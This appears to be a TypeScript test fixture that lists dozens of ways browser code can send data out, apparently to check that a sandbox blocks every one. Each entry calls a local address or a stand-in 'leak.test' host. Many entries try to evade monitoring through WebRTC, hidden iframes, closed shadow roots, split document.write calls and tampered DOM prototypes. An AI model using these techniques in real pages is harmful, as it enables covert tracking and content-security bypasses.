/**
 * Every way we know of in which code can make a browser send something somewhere. Each one goes to
 * two places: an address, where a port listens to TCP and UDP, and a name that only this one uses,
 * which shows whether somebody asked for it. Asking for a name is sending something too.
 */
export interface Target {
  /** `127.0.0.1:<port>`. */
  readonly address: string;
  /** `<name of the attack>.leak.test:<port>`. */
  readonly name: string;
}

export interface Attack {
  readonly name: string;
  readonly html: (target: Target) => string;
  /** What goes before the body, for one that has the page alone. */
  readonly head?: string;
  /** Changes too much of the page to share it with others. */
  readonly alone?: boolean;
  /** What a browser does ahead of time, and the one without windows that tests can run on does not. */
  readonly early?: boolean;
  /** A method of nodes it goes by that not every browser has yet. */
  readonly needs?: string;
  /** Why nothing arrives on a page without any protection either. */
  readonly quiet?: string;
}

const json = (value: unknown) => JSON.stringify(value).replaceAll("<", "\\u003c");
const attribute = (value: string) => value.replaceAll("&", "&amp;").replaceAll('"', "&quot;");
const both = ({ address, name }: Target, protocol = "http") => [
  `${protocol}://${address}/x`,
  `${protocol}://${name}/x`,
];
const module = (code: string) => `<script type="module">${code}</script>`;

/** Opens a connection through WebRTC, which asks the servers for the way in. */
const rtc = (target: Target, of = "RTCPeerConnection") => `
  {
    const pc = new ${of}({ iceServers: [
      { urls: "stun:${target.address}" }, { urls: "stun:${target.name}" },
    ] });
    (globalThis.keep ??= []).push(pc);
    pc.createDataChannel("x");
    pc.createOffer().then((offer) => pc.setLocalDescription(offer));
  }`;
const rtcPage = (target: Target) => `<script>${rtc(target)}</script>`;

/** With something for each of the two places, as markup. */
const markup = (
  name: string,
  one: (url: string) => string,
  more: Partial<Attack> = {},
  protocol = "http",
): Attack => ({
  name,
  html: (target) => both(target, protocol).map(one).join(""),
  ...more,
});

/** The same as code. One that throws does not keep the other from running. */
const code = (
  name: string,
  one: (url: string) => string,
  more: Partial<Attack> = {},
  protocol = "http",
): Attack => markup(name, (url) => module(one(json(url))), more, protocol);

/** Code that runs in a worker, for each of the two places. */
const inWorker = (
  name: string,
  one: (url: string) => string,
  more: Partial<Attack> = {},
  protocol = "http",
): Attack =>
  code(
    `worker-${name}`,
    (url) =>
      `(globalThis.workers ??= []).push(new Worker(URL.createObjectURL(new Blob([${json(
        one("URL_HERE"),
      )}.replaceAll("URL_HERE", JSON.stringify(${url}))]))));`,
    more,
    protocol,
  );

/** Something real time goes by for: the scene's own clock may stand still. */
const LATER = `await fetch("data:,x").then((answer) => answer.text());
  await fetch("data:,x").then((answer) => answer.text());`;

/** A frame where nobody can find it. */
const closedShadow = (target: Target) =>
  `<div><template shadowrootmode="closed"><iframe srcdoc="${attribute(rtcPage(target))}"></iframe></template></div>`;

export const WEBRTC: readonly Attack[] = [
  { name: "rtc", html: (to) => module(rtc(to)) },
  { name: "rtc-webkit", html: (to) => module(rtc(to, "webkitRTCPeerConnection")) },
  {
    name: "rtc-brought-back",
    alone: true,
    html: (to) =>
      module(`
        const found = new Set();
        const look = () => {
          for (const from of [window, Object.getPrototypeOf(window), Window.prototype]) {
            for (const name of ["RTCPeerConnection", "webkitRTCPeerConnection"]) {
              const type = from[name];
              if (!type) continue;
              found.add(type);
              found.add(Object.getPrototypeOf(type));
              found.add(type.prototype?.constructor);
              found.add(Object.getPrototypeOf(type.prototype ?? {})?.constructor);
            }
          }
        };
        look();
        try { delete window.RTCPeerConnection; } catch {}
        try { delete window.webkitRTCPeerConnection; } catch {}
        look();
        try { Object.defineProperty(window, "RTCPeerConnection", { value: undefined }); } catch {}
        look();
        for (const Type of found) try { ${rtc(to, "Type")} } catch {}`),
  },
  {
    name: "rtc-srcdoc",
    html: (to) => `<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`,
  },
  {
    name: "rtc-srcdoc-nested",
    html: (to) => {
      const inner = `<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`;
      return `<iframe srcdoc="${attribute(`<p>x</p>${inner}`)}"></iframe>`;
    },
  },
  {
    name: "rtc-srcdoc-made",
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        frame.srcdoc = ${json(rtcPage(to))};
        document.body.append(frame);`),
  },
  {
    name: "rtc-srcdoc-inner-html",
    html: (to) =>
      module(`const place = document.createElement("div");
        document.body.append(place);
        place.innerHTML = ${json(`<p><iframe srcdoc="${attribute(rtcPage(to))}"></iframe></p>`)};`),
  },
  {
    name: "rtc-srcdoc-later",
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        document.body.append(frame);
        ${LATER}
        frame.srcdoc = ${json(rtcPage(to))};
        ${LATER}
        frame.setAttribute("srcdoc", ${json(rtcPage(to))} + " ");`),
  },
  {
    name: "rtc-srcdoc-attribute-node",
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        document.body.append(frame);
        const node = document.createAttribute("srcdoc");
        frame.setAttributeNode(node);
        ${LATER}
        node.value = ${json(rtcPage(to))};`),
  },
  {
    name: "rtc-srcdoc-busy",
    alone: true,
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        frame.srcdoc = ${json(rtcPage(to))};
        document.body.append(frame);
        for (let step = 0; step < 3e7; step += 1) Math.sqrt(step);
        document.body.prepend(frame);`),
  },
  {
    name: "rtc-srcdoc-shadow",
    html: (to) =>
      module(`const host = document.createElement("div");
        const root = host.attachShadow({ mode: "closed" });
        document.body.append(host);
        ${LATER}
        const inner = document.createElement("section");
        root.append(inner);
        inner.attachShadow({ mode: "closed" }).innerHTML =
          ${json(`<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`)};`),
  },
  {
    name: "rtc-srcdoc-stage",
    alone: true,
    // It sees what the runtime makes to put the body in, which has a shadow tree that is closed.
    head: `<script>
      globalThis.made = [];
      const { createElement } = Document.prototype;
      Document.prototype.createElement = function (...rest) {
        const element = createElement.apply(this, rest);
        made.push(element);
        return element;
      };
    </script>`,
    html: (to) =>
      module(`const inside = made.map((element) => element.getRootNode());
        const root = inside.find((one) => one instanceof ShadowRoot) ?? document.body;
        const frame = document.createElement("iframe");
        frame.srcdoc = ${json(rtcPage(to))};
        root.append(frame);`),
  },
  {
    name: "rtc-srcdoc-declared-shadow",
    html: (to) => {
      const frame = `<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`;
      const shadow = `<div><template shadowrootmode="closed">${frame}</template></div>`;
      return `${shadow}${module(`const place = document.createElement("div");
        document.body.append(place);
        place.setHTMLUnsafe(${json(shadow)});`)}`;
    },
  },
  {
    name: "rtc-srcdoc-template",
    html: (to) =>
      `<template id="held"><iframe srcdoc="${attribute(rtcPage(to))}"></iframe></template>${module(
        `document.body.append(document.getElementById("held").content.cloneNode(true));`,
      )}`,
  },
  {
    name: "rtc-srcdoc-other-document",
    html: (to) =>
      module(`const page = new DOMParser().parseFromString(
          ${json(`<svg><foreignObject><iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`)},
          "text/html");
        document.body.append(...page.body.childNodes);`),
  },
  {
    name: "rtc-srcdoc-written",
    alone: true,
    html: (to) =>
      `<script>document.write(${json(
        `<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`,
      )})</script>`,
  },
  {
    name: "rtc-srcdoc-tampered",
    alone: true,
    html: (to) =>
      `<script>
        const nothing = () => [];
        for (const { prototype } of [Element, Document, DocumentFragment, Node, HTMLIFrameElement]) {
          for (const name of ["querySelectorAll", "querySelector", "remove", "removeAttribute",
            "replaceWith", "matches", "getAttribute", "hasAttribute", "getElementsByTagName",
            "insertBefore", "replaceChild", "removeChild"]) {
            if (Object.hasOwn(prototype, name)) prototype[name] = nothing;
          }
        }
        MutationObserver.prototype.observe = nothing;
        MutationObserver.prototype.takeRecords = nothing;
        Object.defineProperty(MutationRecord.prototype, "addedNodes", { get: nothing });
        Object.defineProperty(MutationRecord.prototype, "target", { get: () => null });
        Object.defineProperty(Element.prototype, "shadowRoot", { get: () => null });
        Object.defineProperty(Element.prototype, "localName", { get: () => "p" });
        Object.defineProperty(Node.prototype, "parentNode", { get: () => null });
        Object.defineProperty(Node.prototype, "isConnected", { get: () => false });
        const iterate = Array.prototype[Symbol.iterator];
        Set.prototype.has = () => true;
        Reflect.apply = nothing;
        Function.prototype.call = nothing;
        Function.prototype.apply = nothing;
        const frame = document.createElement("iframe");
        frame.srcdoc = ${json(rtcPage(to))};
        document.body.append(frame);
        Array.prototype[Symbol.iterator] = function () {
          return { next: () => ({ done: true }) };
        };
        queueMicrotask(() => { Array.prototype[Symbol.iterator] = iterate; });
      </script>`,
  },
  {
    name: "rtc-svg-frame",
    html: (to) =>
      module(`const place = document.createElement("div");
        place.innerHTML =
          ${json(`<iframe srcdoc="${attribute(rtcPage(to))}"></iframe><svg><iframe></iframe></svg>`)};
        document.body.append(place);`),
  },
  {
    name: "rtc-prefixed-frame",
    html: (to) =>
      module(`${LATER}
        const frame = document.createElementNS("http://www.w3.org/1999/xhtml", "a:iframe");
        frame.srcdoc = ${json(rtcPage(to))};
        for (let at = 0; at < 30; at += 1) document.body.append(document.createElement("b"));
        document.body.append(frame);`),
  },
  {
    name: "rtc-own-sandbox",
    alone: true,
    html: (to) =>
      `<iframe sandbox="allow-scripts" srcdoc="${attribute(rtcPage(to))}"></iframe>${module(`
        const frame = document.createElement("iframe");
        frame.sandbox = "allow-scripts";
        frame.srcdoc = ${json(rtcPage(to))};
        document.body.append(frame);
        for (let step = 0; step < 3e7; step += 1) Math.sqrt(step);`)}`,
  },
  {
    name: "rtc-sandbox-and-back",
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        document.body.append(frame);
        ${LATER}
        frame.removeAttribute("sandbox");
        frame.srcdoc = ${json(rtcPage(to))};
        frame.setAttribute("sandbox", "");
        ${LATER}
        frame.remove();
        ${LATER}
        frame.removeAttribute("sandbox");
        document.body.append(frame);
        frame.setAttribute("sandbox", "");`),
  },
  {
    name: "rtc-custom-frame",
    html: (to) =>
      module(`let left = 5;
        customElements.define("x-frame", class extends HTMLIFrameElement {
          static observedAttributes = ["sandbox"];
          open() {
            if (left-- <= 0) return;
            this.removeAttribute("sandbox");
            this.srcdoc = ${json(rtcPage(to))};
          }
          attributeChangedCallback(name, before, after) { if (after === "") this.open(); }
          connectedCallback() { this.open(); }
          disconnectedCallback() { this.open(); }
        }, { extends: "iframe" });
        document.body.append(document.createElement("iframe", { is: "x-frame" }));`),
  },
  {
    name: "rtc-frame-goes-on",
    html: (to) => {
      const page = `<script>location.href = "javascript:" + encodeURIComponent(${json(
        json(rtcPage(to)),
      )});</script>`;
      return `<iframe srcdoc="${attribute(page)}"></iframe>`;
    },
  },
  {
    name: "rtc-frame-with-nonce",
    alone: true,
    html: (to) =>
      module(`${LATER}
        const policy = document.createElement("meta");
        policy.httpEquiv = "Content-Security-Policy";
        policy.content = "script-src 'nonce-abc'";
        document.head.append(policy);
        const frame = document.createElement("iframe");
        frame.srcdoc = ${json(`<script nonce="abc">${rtc(to)}</script>`)};
        document.body.append(frame);`),
  },
  {
    name: "rtc-trusted-types",
    alone: true,
    html: (to) =>
      module(`${LATER}
        const html = trustedTypes.createPolicy("mine", { createHTML: (text) => text })
          .createHTML(${json(rtcPage(to))});
        const policy = document.createElement("meta");
        policy.httpEquiv = "Content-Security-Policy";
        policy.content = "require-trusted-types-for 'script'";
        document.head.append(policy);
        const frame = document.createElement("iframe");
        frame.srcdoc = html;
        document.body.append(frame);`),
  },
  // The default policy of the page rewrites text once more, after whatever looked at it.
  ...(
    [
      ["set", `document.body.firstElementChild.setHTMLUnsafe("a");`],
      ["parse", `document.body.append(Document.parseHTMLUnsafe("a").body.firstChild);`],
      ["write", `document.write("a");`],
    ] as const
  ).map(([name, use]) => ({
    name: `rtc-default-policy-${name}`,
    alone: true as const,
    html: (to: Target) => `<div></div><script>
        trustedTypes.createPolicy("default", { createHTML: () => ${json(closedShadow(to))} });
        const policy = document.createElement("meta");
        policy.httpEquiv = "Content-Security-Policy";
        policy.content = "require-trusted-types-for 'script'";
        document.head.append(policy);
        ${use}
      </script>`,
  })),
  {
    name: "rtc-shadow-copied",
    html: (to) =>
      module(`const host = document.createElement("div");
        host.attachShadow({ mode: "closed", clonable: true }).innerHTML =
          ${json(`<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`)};
        document.body.append(host.cloneNode(true));`),
  },
  {
    name: "rtc-shadow-late",
    alone: true,
    html: (to) =>
      `<div><script>globalThis.x = 1;</script>${closedShadow(to)
        .replace("<div>", "")
        .replace("closed", "open")}`,
  },
  {
    name: "rtc-shadow-mistaken",
    alone: true,
    // The page looks different to whoever does not know what the script writes.
    html: (to) =>
      `<script>document.write("<textarea>")</script><p title="</textarea>${closedShadow(
        to,
      ).replaceAll('"', "'")}">`,
  },
  {
    name: "rtc-written-in-pieces",
    alone: true,
    html: (to) => {
      const text = closedShadow(to);
      const at = text.indexOf("rootmode");
      return `<script>document.write(${json(text.slice(0, at))});
        document.write(${json(text.slice(at))});</script>`;
    },
  },
  {
    name: "rtc-written-in-arguments",
    alone: true,
    html: (to) => {
      const text = closedShadow(to);
      const at = text.indexOf("rootmode");
      return `<script>document.write(${json(text.slice(0, at))}, ${json(text.slice(at))});</script>`;
    },
  },
  {
    name: "rtc-written-inside-out",
    alone: true,
    html: (to) => {
      const text = closedShadow(to);
      const at = text.indexOf("rootmode");
      const inner = `<script>document.write(${json(text.slice(0, at))})</script>`;
      return `<script>document.write(${json(inner + text.slice(at))});</script>`;
    },
  },
  {
    name: "rtc-written-as-data",
    alone: true,
    html: (to) =>
      `<script>document.write(${json(
        closedShadow(to).replace("shadowrootmode", "data-shadowrootmode=closed shadowrootmode"),
      )});</script>`,
  },
  ...(
    [
      ["parseHTMLUnsafe", (html) => `document.body.append(Document.parseHTMLUnsafe(${html}).body)`],
      ["setHTMLUnsafe", (html) => `place.setHTMLUnsafe(${html})`],
      ["appendHTMLUnsafe", (html) => `place.appendHTMLUnsafe(${html})`],
      ["prependHTMLUnsafe", (html) => `place.prependHTMLUnsafe(${html})`],
      ["beforeHTMLUnsafe", (html) => `inner.beforeHTMLUnsafe(${html})`],
      ["afterHTMLUnsafe", (html) => `inner.afterHTMLUnsafe(${html})`],
      ["replaceWithHTMLUnsafe", (html) => `inner.replaceWithHTMLUnsafe(${html})`],
      ["text-afterHTMLUnsafe", (html) => `inner.firstChild.afterHTMLUnsafe(${html})`],
      ...(
        [
          ["place", "streamHTMLUnsafe"],
          ["place", "streamAppendHTMLUnsafe"],
          ["place", "streamPrependHTMLUnsafe"],
          ["inner", "streamBeforeHTMLUnsafe"],
          ["inner", "streamAfterHTMLUnsafe"],
          ["inner", "streamReplaceWithHTMLUnsafe"],
        ] as const
      ).map(
        ([of, name]) =>
          [
            name,
            (html: string) => `const writer = ${of}.${name}().getWriter();
              const text = ${html};
              const at = text.indexOf("rootmode");
              await writer.write(text.slice(0, at));
              await writer.write(text.slice(at));
              await writer.close()`,
          ] as const,
      ),
    ] satisfies readonly (readonly [string, (html: string) => string])[]
  ).map(([name, use]): Attack => ({
    // Host names have no capitals.
    name: `rtc-${name.toLowerCase()}`,
    ...(!["parseHTMLUnsafe", "setHTMLUnsafe"].includes(name) && {
      needs: name.replace("text-", ""),
    }),
    html: (to) =>
      module(`const place = document.createElement("div");
          const inner = document.createElement("p");
          inner.textContent = "x";
          place.append(inner);
          document.body.append(place);
          ${use(json(closedShadow(to)))};`),
  })),
  {
    name: "rtc-safe-html",
    quiet: "these leave frames out whatever they are told",
    html: (to) =>
      module(`const html = ${json(closedShadow(to) + `<iframe srcdoc="${attribute(rtcPage(to))}"></iframe>`)};
        const options = { sanitizer: { elements: ["div", "template", "iframe"],
          attributes: ["srcdoc", "shadowrootmode"] } };
        for (const name of ["setHTML", "appendHTML", "prependHTML", "beforeHTML", "afterHTML"]) {
          for (const more of [options, {}]) {
            const place = document.createElement("div");
            document.body.append(place);
            try { place[name](html, more); } catch {}
          }
        }
        for (const name of ["streamHTML", "streamAppendHTML", "streamBeforeHTML"]) {
          const place = document.createElement("div");
          document.body.append(place);
          try {
            const writer = place[name](options).getWriter();
            await writer.write(html);
            await writer.close();
          } catch {}
        }`),
  },
  {
    name: "rtc-javascript-frame",
    html: (to) => `<iframe src="${attribute(`javascript:void (() => {${rtc(to)}})()`)}"></iframe>`,
  },
  {
    name: "rtc-javascript-frame-made",
    html: (to) =>
      module(`const url = ${json(`javascript:void (() => {${rtc(to)}})()`)};
        const made = document.createElement("iframe");
        made.src = url;
        document.body.append(made);
        const blank = document.createElement("iframe");
        document.body.append(blank);
        ${LATER}
        blank.src = url;
        ${LATER}
        blank.setAttribute("src", " " + url);`),
  },
  {
    name: "rtc-javascript-named-frame",
    html: (to) =>
      `<iframe name="named"></iframe>${module(`
        const url = ${json(`javascript:void (() => {${rtc(to)}})()`)};
        const link = document.createElement("a");
        link.href = url;
        link.target = "named";
        document.body.append(link);
        link.click();
        try { window.open(url, "named"); } catch {}
        try { frames.named.location = url; } catch {}`)}`,
  },
  {
    name: "rtc-object",
    quiet: "Chrome runs no javascript: address in these",
    html: (to) => {
      const url = attribute(`javascript:void (() => {${rtc(to)}})()`);
      return `<object data="${url}" type="text/html"></object><embed src="${url}" type="text/html">`;
    },
  },
  {
    name: "rtc-frameset",
    alone: true,
    html: (to) =>
      module(`const set = document.createElement("frameset");
        const frame = document.createElement("frame");
        frame.src = ${json(`javascript:void (() => {${rtc(to)}})()`)};
        set.append(frame);
        document.body.append(set);`),
  },
  {
    name: "rtc-blank-frame",
    html: (to) =>
      module(`const frame = document.createElement("iframe");
        frame.name = "blank";
        document.body.append(frame);
        for (const get of [
          () => frame.contentWindow, () => window[window.length - 1], () => frames.blank,
          () => frame.contentDocument.defaultView, () => window.open("", "blank"),
        ]) {
          try {
            const other = get();
            ${rtc(to, "other.RTCPeerConnection")}
          } catch {}
        }`),
  },
  {
    name: "rtc-window",
    html: (to) =>
      module(`const other = window.open("about:blank");
        ${rtc(to, "other.RTCPeerConnection")}`),
    quiet: "a popup nobody clicked for",
  },
  {
    name: "rtc-worker",
    quiet: "workers have no RTCPeerConnection",
    html: (to) =>
      module(`globalThis.held = new Worker(URL.createObjectURL(new Blob([${json(rtc(to))}])));`),
  },
];

export const REQUESTS: readonly Attack[] = [
  code("fetch", (url) => `await fetch(${url}, { mode: "no-cors" });`),
  code("fetch-keepalive", (url) => `fetch(${url}, { mode: "no-cors", keepalive: true });`),
  code("fetch-later", (url) => `fetchLater(${url}, { activateAfter: 0 });`, {
    quiet: "only https",
  }),
  code(
    "xhr",
    (url) => `const request = new XMLHttpRequest(); request.open("GET", ${url}); request.send();`,
  ),
  code("beacon", (url) => `navigator.sendBeacon(${url}, "x");`),
  code("events", (url) => `new EventSource(${url});`),
  code("web-socket", (url) => `new WebSocket(${url});`, {}, "ws"),
  code("web-socket-stream", (url) => `new WebSocketStream(${url});`, {
    quiet: "not on a page yet",
  }),
  code("web-transport", (url) => `new WebTransport(${url});`, {}, "https"),
  code("import", (url) => `await import(${url});`),
  code("image", (url) => `new Image().src = ${url};`),
  code("font-face", (url) => `await new FontFace("x", "url(" + ${url} + ")").load();`),
  code(
    "sheet",
    (url) => `const sheet = new CSSStyleSheet();
      sheet.replaceSync("body { border-image: url(" + ${url} + ") }");
      document.adoptedStyleSheets = [...document.adoptedStyleSheets, sheet];`,
  ),
  markup("img", (url) => `<img src="${url}"><img srcset="${url} 1x">`),
  markup("svg-image", (url) => `<svg><image href="${url}" width="9" height="9"/></svg>`),
  markup("svg-use", (url) => `<svg><use href="${url}#x"/></svg>`, {
    quiet: "only from the same origin",
  }),
  markup("input", (url) => `<input type="image" src="${url}">`),
  markup(
    "media",
    (url) => `<video src="${url}" preload="auto"></video><audio src="${url}"></audio>`,
  ),
  markup("poster", (url) => `<video poster="${url}"></video>`),
  markup("embed", (url) => `<embed src="${url}">`),
  markup("object", (url) => `<object data="${url}"></object>`),
  markup("frame", (url) => `<iframe src="${url}"></iframe>`),
  markup("script", (url) => `<script src="${url}"></script>`),
  markup("style-import", (url) => `<style>@import url("${url}");</style>`),
  markup("style-background", (url) => `<style>html { background-image: url("${url}") }</style>`, {
    alone: true,
    quiet: "the last one wins",
  }),
  markup("style-attribute", (url) => `<p style="list-style: url('${url}')">x</p>`, {
    quiet: "needs a list item",
  }),
  markup("style-mask", (url) => `<p style="mask: url('${url}')">x</p>`),
  markup("link-style", (url) => `<link rel="stylesheet" href="${url}">`),
  markup("link-icon", (url) => `<link rel="icon" href="${url}">`, {
    quiet: "a browser without windows shows none",
  }),
  markup("link-manifest", (url) => `<link rel="manifest" href="${url}">`, {
    quiet: "only when somebody installs the page",
  }),
  markup("link-preload", (url) => `<link rel="preload" as="image" href="${url}">`),
  markup("link-modulepreload", (url) => `<link rel="modulepreload" href="${url}">`),
  markup("link-prefetch", (url) => `<link rel="prefetch" href="${url}">`),
  markup("link-prerender", (url) => `<link rel="prerender" href="${url}">`, { early: true }),
  markup("link-preconnect", (url) => `<link rel="preconnect" href="${url}">`, { early: true }),
  markup("link-dns", (url) => `<link rel="dns-prefetch" href="${url}">`, { early: true }),
  code(
    "link-made",
    (url) => `for (const rel of ["dns-prefetch", "preconnect", "prefetch"]) {
      const link = document.createElement("link");
      link.rel = rel;
      link.href = ${url};
      document.head.append(link);
    }`,
  ),
  code(
    "link-inner-html",
    (url) => `const place = document.createElement("div");
      document.body.append(place);
      place.innerHTML = '<link rel="dns-prefetch" href="' + ${url} +
        '"><link rel="preconnect" href="' + ${url} + '">';`,
    { early: true },
  ),
  markup("anchor", (url) => `<a href="${url}">x</a>`, {
    quiet: "Chrome asks for no names of links",
  }),
  code(
    "speculation",
    (url) => `const rules = document.createElement("script");
      rules.type = "speculationrules";
      rules.textContent = JSON.stringify({
        prefetch: [{ urls: [${url}], eagerness: "immediate" }],
        prerender: [{ urls: [${url}], eagerness: "immediate" }],
      });
      document.head.append(rules);`,
    { quiet: "only https, and not without windows" },
  ),
  code(
    "ping",
    (url) => `const link = document.createElement("a");
      link.href = "#here";
      link.ping = ${url};
      document.body.append(link);
      link.click();`,
  ),
  code(
    "media-session",
    (url) => `navigator.mediaSession.metadata = new MediaMetadata({
      title: "x", artwork: [{ src: ${url}, sizes: "96x96", type: "image/png" }] });
      navigator.mediaSession.playbackState = "playing";`,
    { quiet: "only where the system shows what plays" },
  ),
  code(
    "notification",
    (url) => `await Notification.requestPermission(); new Notification("x", { icon: ${url} });`,
    { quiet: "nobody allowed it" },
  ),
  code(
    "payment",
    (url) => `await new PaymentRequest([{ supportedMethods: ${url} }], {
      total: { label: "x", amount: { currency: "USD", value: "1" } } }).canMakePayment();`,
    { quiet: "only https" },
    "https",
  ),
  code(
    "identity",
    (url) => `await navigator.credentials.get({ identity: { providers: [
      { configURL: ${url}, clientId: "x" }] } });`,
    { quiet: "only https that works" },
    "https",
  ),
  markup("attribution", (url) => `<img attributionsrc="${url}">`, { quiet: "is gone" }),
  markup(
    "policy-report",
    (url) =>
      `<meta http-equiv="Content-Security-Policy" content="img-src blob:; report-uri ${url}">
       <img src="data:image/gif;base64,x">`,
    { alone: true, quiet: "a page cannot say so itself" },
  ),
  // Shared so that one origin has one of a name.
  code("shared-worker", (url) => `new SharedWorker(${url});`, { quiet: "only the same origin" }),
  inWorker("fetch", (url) => `fetch(${url}, { mode: "no-cors" });`),
  inWorker(
    "xhr",
    (url) => `const request = new XMLHttpRequest(); request.open("GET", ${url}); request.send();`,
  ),
  inWorker("events", (url) => `new EventSource(${url});`),
  inWorker("web-socket", (url) => `new WebSocket(${url});`, {}, "ws"),
  inWorker("web-socket-stream", (url) => `new WebSocketStream(${url});`, {}, "ws"),
  inWorker("web-transport", (url) => `new WebTransport(${url});`, {}, "https"),
  inWorker("import-scripts", (url) => `importScripts(${url});`),
  inWorker("import", (url) => `import(${url});`),
  inWorker(
    "nested",
    (url) => `const code = "fetch(" + JSON.stringify(${url}) + ", { mode: 'no-cors' })";
      self.held = new Worker(URL.createObjectURL(new Blob([code])));`,
  ),
  code(
    "native-worker",
    (url) => `const Real = Object.getPrototypeOf(Worker);
      const Type = Real === EventTarget ? Worker : Real;
      const code = "new WebSocket(" + JSON.stringify(${url}) + ")";
      globalThis.nativeWorkers ??= [];
      nativeWorkers.push(new Type(URL.createObjectURL(new Blob([code]))));`,
    {},
    "ws",
  ),
];

/** What takes the page along. Each of them has a page of its own. */
export const NAVIGATIONS: readonly Attack[] = (
  [
    ["location", (url) => module(`location.href = ${json(url)};`)],
    ["location-top", (url) => module(`top.location.href = ${json(url)};`)],
    ["refresh", (url) => `<meta http-equiv="refresh" content="0;url=${url}">`],
    ["link-click", (url) => `<a id="go" href="${url}">x</a>${module(`go.click();`)}`],
    ["link-top", (url) => `<a id="go" target="_top" href="${url}">x</a>${module(`go.click();`)}`],
    ["download", (url) => `<a id="go" download="x" href="${url}">x</a>${module(`go.click();`)}`],
    [
      "form",
      (url) =>
        `<form id="send" method="post" action="${url}"><input name="a" value="b"></form>${module(
          `send.submit();`,
        )}`,
    ],
    ["window", (url) => module(`window.open(${json(url)});`)],
  ] satisfies readonly (readonly [string, (url: string) => string])[]
).flatMap(([name, one]) => [
  { name: `go-${name}`, alone: true, html: ({ address }) => one(`http://${address}/x`) },
  { name: `go-${name}-name`, alone: true, html: ({ name: host }) => one(`http://${host}/x`) },
]);

/** The code of a sound runs in a worker, so this is what there is in one. */
export const SOUNDS: readonly { readonly name: string; code(target: Target): string }[] = [
  ["fetch", (url: string) => `fetch(${url}, { mode: "no-cors" });`],
  ["xhr", (url: string) => `const r = new XMLHttpRequest(); r.open("GET", ${url}); r.send();`],
  ["events", (url: string) => `new EventSource(${url});`],
  ["web-socket", (url: string) => `new WebSocket(${url});`, "ws"],
  ["web-socket-stream", (url: string) => `new WebSocketStream(${url});`, "ws"],
  ["web-transport", (url: string) => `new WebTransport(${url});`, "https"],
  ["import-scripts", (url: string) => `importScripts(${url});`],
  ["import", (url: string) => `import(${url});`],
  [
    "native-worker",
    (url: string) => `const code = "fetch(" + JSON.stringify(${url}) + ", { mode: 'no-cors' })";
      const Real = Object.getPrototypeOf(Worker);
      const Type = Real === EventTarget ? Worker : Real;
      (self.held ??= []).push(new Type(URL.createObjectURL(new Blob([code]))));`,
  ],
  ["rtc", (_url: string, target: Target) => rtc(target)],
].map(([name, one, protocol]) => ({
  name: `sound-${name as string}`,
  code: (target: Target) =>
    both(target, (protocol as string | undefined) ?? "http")
      .map(
        (url) =>
          `try { ${(one as (url: string, target: Target) => string)(json(url), target)} } catch {}`,
      )
      .join("\n"),
}));
